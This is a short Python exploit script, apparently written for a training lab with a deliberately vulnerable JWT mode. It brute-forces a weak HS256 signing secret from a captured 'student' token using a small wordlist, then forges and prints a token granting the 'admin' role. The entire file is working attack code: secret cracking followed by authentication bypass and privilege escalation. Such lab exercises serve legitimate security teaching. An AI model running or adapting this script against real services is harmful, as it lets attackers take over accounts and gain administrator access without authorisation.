#!/usr/bin/env python3
"""Crack the weak HS256 secret from a vulnerable-mode token and forge an admin token."""

import base64
import hashlib
import hmac
import json
import sys

# Small sample wordlist representing an offline dictionary attack.
WORDLIST = ["password", "123456", "secret", "admin", "jwt", "qwerty", "letmein"]


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def sign(signing_input: str, secret: str) -> str:
    mac = hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256).digest()
    return b64url(mac)


def crack_secret(token: str) -> str:
    try:
        header, payload, signature = token.strip().split(".")
    except ValueError:
        sys.exit("error: expected a three-part JWT")

    signing_input = f"{header}.{payload}"
    for candidate in WORDLIST:
        if hmac.compare_digest(sign(signing_input, candidate), signature):
            return candidate
    sys.exit("secret not found in wordlist")


def main() -> None:
    if len(sys.argv) != 2:
        print(f"usage: {sys.argv[0]} <student-jwt>", file=sys.stderr)
        sys.exit(2)

    secret = crack_secret(sys.argv[1])
    header = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    payload = b64url(
        json.dumps(
            {"username": "student", "role": "admin", "exp": 1}, separators=(",", ":")
        ).encode()
    )
    signing_input = f"{header}.{payload}"
    forged = f"{signing_input}.{sign(signing_input, secret)}"

    print(f"recovered secret: {secret}")
    print(f"forged admin token: {forged}")


if __name__ == "__main__":
    main()
